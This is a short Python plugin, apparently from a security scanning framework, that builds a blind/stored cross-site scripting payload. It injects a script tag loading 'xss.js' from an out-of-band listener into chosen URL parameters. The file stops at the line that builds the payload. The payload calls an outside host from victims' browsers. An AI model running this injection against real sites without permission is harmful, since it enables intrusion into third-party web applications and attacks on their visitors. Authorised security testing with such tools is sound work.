"""Blind / stored XSS: inject a script that calls the listener."""

from __future__ import annotations

from core.poc_api import PocContext, PocPlugin, Status
from core.plugin_api import Severity


class BlindXss(PocPlugin):
    id = "poc.xss_blind"
    name = "Blind / stored XSS"
    description = "Injects a script tag pointing at the listener and waits for a browser."
    version = "1.0.0"
    order = 42
    needs = ("oob", "params")

    def run(self, ctx: PocContext) -> None:
        oob = ctx.config.get("_oob")
        if oob is None:
            return
        timeout = float(ctx.config.get("oob_timeout", 20) or 20)

        for url, param in ctx.pick("xss", limit=8):
            token = oob.new_token()
            payload = f'<script src="{oob.url_for(token, "xss.js")}">
